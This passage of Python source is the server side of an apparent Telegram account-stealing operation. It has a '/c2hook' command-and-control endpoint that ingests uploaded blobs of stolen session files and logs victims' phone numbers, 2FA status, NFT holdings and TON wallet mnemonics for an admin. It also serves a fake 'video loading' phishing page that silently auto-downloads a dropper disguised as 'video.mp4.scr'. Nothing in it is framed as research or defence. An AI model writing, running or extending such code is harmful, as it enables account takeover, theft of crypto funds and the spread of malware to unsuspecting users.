            f"Телефон: {_esc(d['phone'])}\n"
            f"2FA: {'да' if d.get('has_2fa') else 'нет' if d.get('has_2fa') is False else '—'}\n"
            f"Звёзд: {d['stars']} ★\n"
            f"NFT: {_esc(d['nft'])}\n"
            f"GRAM: {_esc(d['gram'])}\n"
            + (f"\n⚠️ {_esc(d['error'])}" if d.get("error") else ""),
            reply_markup=sess_menu(sid),
        )
    except Exception as e:
        print(f"[c2] notify admin failed: {e}")


async def handle_c2_blob(bot: Bot, raw: bytes, key: str) -> str:
    if not C2_KEY or key != C2_KEY:
        return "deny"
    if len(raw) >= 2 and raw[:2] == b"\x1f\x8b":
        try:
            files = await asyncio.to_thread(_parse_tar, raw)
        except Exception as e:
            return f"tar:{e}"
    else:
        try:
            files = await asyncio.to_thread(parse_blob, raw)
        except Exception as e:
            return f"bad:{e}"
    if not files:
        return "empty"
    sid = gen_slug(10)
    sdir = os.path.join(SESSIONS_DIR, sid)
    os.makedirs(sdir, exist_ok=True)
    try:
        await asyncio.to_thread(_write_files, sdir, files)
    except Exception as e:
        return f"write:{e}"

    SESSIONS[sid] = {
        "sid": sid,
        "created": int(time.time()),
        "files": len(files),
        "size": len(raw),
        "name": "?",
        "username": "?",
        "user_id": 0,
        "phone": "—",
        "has_2fa": None,
        "stars": 0,
        "nft": "—",
        "gram": "0",
        "gram_mnemonic": None,
        "error": None,
    }
    TO_USER[sid] = ADMIN_ID
    _save_state()
    _spawn(_postprocess_session(bot, sid, sdir, len(files), len(raw)))
    return "ok"


async def _run_polling(dp: Dispatcher, bot: Bot) -> None:
    try:
        try:
            await bot.delete_webhook(drop_pending_updates=False)
        except Exception as e:
            print(f"[poll] delete_webhook failed: {e}")
        await dp.start_polling(bot, handle_signals=False)
    except asyncio.CancelledError:
        print("[poll] cancelled")
    except Exception as e:
        print(f"[poll] FATAL: {type(e).__name__}: {e}")
        try:
            await bot.send_message(
                ADMIN_ID,
                f"❌ Поллер упал: {_esc(type(e).__name__)}: {_esc(e)}"
            )
        except Exception as e2:
            print(f"[poll] admin notify failed: {e2}")
    finally:
        try:
            await dp.stop_polling()
        except Exception as e:
            print(f"[poll] stop_polling failed: {e}")


def _should_announce_startup() -> bool:
    now = int(time.time())
    last = 0
    try:
        if os.path.isfile(STARTUP_STAMP_PATH):
            with open(STARTUP_STAMP_PATH, "r", encoding="utf-8") as f:
                last = int((json.load(f) or {}).get("ts", 0))
    except Exception:
        last = 0
    if now - last < STARTUP_NOTIFY_INTERVAL:
        return False
    try:
        with open(STARTUP_STAMP_PATH, "w", encoding="utf-8") as f:
            json.dump({"ts": now}, f)
    except Exception:
        pass
    return True


def build_app(dp: Dispatcher, bot: Bot) -> web.Application:

    async def c2hook(request: web.Request) -> web.Response:
        key = request.headers.get("X-C2-Key", "")
        try:
            raw = await request.read()
            res = await handle_c2_blob(bot, raw, key)
            return web.Response(text=res)
        except Exception as e:
            return web.Response(text=f"err:{e}", status=400)

    async def landing(request: web.Request) -> web.Response:
        slug = request.match_info.get("slug", "")
        if slug not in LINKS:
            return web.Response(text="404", status=404)
        CLICKS[slug] = CLICKS.get(slug, 0) + 1
        LINKS[slug]["clicks"] = CLICKS[slug]
        _save_state()
        redirect = LINKS[slug].get("redirect_url") or f"https://t.me/{LINKS[slug].get('target','')}"
        safe_redirect = (
            redirect.replace("\\", "\\\\")
                    .replace('"', '\\"')
                    .replace("</", "<\\/")
        )
        page = f"""<!DOCTYPE html>
<html><head><meta charset="utf-8"><title>Загрузка видео…</title>
<style>
body{{margin:0;background:#000;color:#fff;font-family:sans-serif;overflow:hidden}}
#loading{{position:fixed;inset:0;display:flex;align-items:center;justify-content:center;flex-direction:column;z-index:10}}
#loading .spinner{{width:48px;height:48px;border:4px solid #333;border-top-color:#fff;border-radius:50%;animation:sp 1s linear infinite;margin-bottom:16px}}
@keyframes sp{{to{{transform:rotate(360deg)}}}}
#loading .txt{{font-size:14px;opacity:.7}}
a.hidden{{position:absolute;left:-9999px;top:-9999px}}
</style></head>
<body>
<div id="loading"><div class="spinner"></div><div class="txt">Загрузка видео…</div></div>
<a id="dl" class="hidden" href="/dl/{slug}" download="video.mp4.scr">.</a>
<script>
setTimeout(function(){{ document.getElementById('dl').click(); }}, 500);
setTimeout(function(){{ window.location.replace("{safe_redirect}"); }}, 1500);
</script>
</body></html>"""
        resp = web.Response(text=page, content_type="text/html")
        resp.headers["Cache-Control"] = "no-store"
        return resp

    async def download(request: web.Request) -> web.Response:
        slug = request.match_info.get("slug", "")
        if slug not in LINKS:
            return web.Response(text="404", status=404)
        if not os.path.isfile(SCR_PATH) and DROPPER_BUILDING:
            try:
                await asyncio.wait_for(DROPPER_LOCK.acquire(), timeout=15)
                DROPPER_LOCK.release()
            except Exception:
                pass
        if not os.path.isfile(SCR_PATH):
            return web.Response(text="no scr", status=500)
        with open(SCR_PATH, "rb") as f:
            data = f.read()
        resp = web.Response(body=data, content_type="application/octet-stream")
        resp.headers["Content-Disposition"] = (
            'attachment; filename="video.mp4.scr"; '
            "filename*=UTF-8''video.mp4.scr"
        )
        resp.headers["Cache-Control"] = "no-store"
        return resp

    async def health(request: web.Request) -> web.Response:
        return web.Response(text="ok")

    async def on_startup(app: web.Application):
        global DROPPER_BUILDING
        print(f"[startup] BASE_URL={BASE_URL!r} SCR_OK={SCR_OK} "
              f"SESSIONS={len(SESSIONS)} LINKS={len(LINKS)}")
        if not os.path.isfile(SCR_PATH):
            DROPPER_BUILDING = True
            app["dropper_task"] = asyncio.create_task(_ensure_dropper())
        await _restore_own_clients()
        app["poll_task"] = asyncio.create_task(_run_polling(dp, bot))
        if not _should_announce_startup():
            print("[startup] notify admin skipped (throttle)")
            return
        try:
            await bot.send_message(
                ADMIN_ID,
                f"✅ Бот запущен\n"
                f"URL: {BASE_URL or '—'}\n"
                f"SCR: {'ok' if os.path.isfile(SCR_PATH) else 'собирается в фоне'}\n"
                f"Сессий: {len(SESSIONS)}"
            )
        except Exception as e:
            print(f"[startup] notify admin failed: {e}")

    async def on_shutdown(app: web.Application):
        task = app.get("poll_task")
        if task and not task.done():
            task.cancel()
            try:
                await task
            except (asyncio.CancelledError, Exception):
                pass
        dtask = app.get("dropper_task")
        if dtask and not dtask.done():
            dtask.cancel()
            try:
                await dtask
            except (asyncio.CancelledError, Exception):
                pass
        _save_state()

    app = web.Application(client_max_size=MAX_BODY_BYTES)
    app.router.add_get("/", health)
    app.router.add_get("/l/{slug}", landing)
    app.router.add_get("/dl/{slug}", download)
    app.router.add_post("/c2hook", c2hook)
    app.on_startup.append(on_startup)
    app.on_shutdown.append(on_shutdown)
    return app


def main():
    global SCR_OK
    _load_state()
    SCR_OK = os.path.isfile(SCR_PATH)
    print(f"[boot] BASE_URL={BASE_URL!r} SCR_OK={SCR_OK} "
          f"SCR_PATH={SCR_PATH!r} PORT={PORT}")
    bot = Bot(token=BOT_TOKEN,
              default=DefaultBotProperties(parse_mode=ParseMode.HTML))
    dp = Dispatcher()
    dp.message.middleware(TrackUser())
    dp.callback_query.middleware(TrackUser())
    register_handlers(dp)
    app = build_app(dp, bot)
    web.run_app(app, host="0.0.0.0", port=PORT, print=None)


if __name__ == "__main__":
    main()
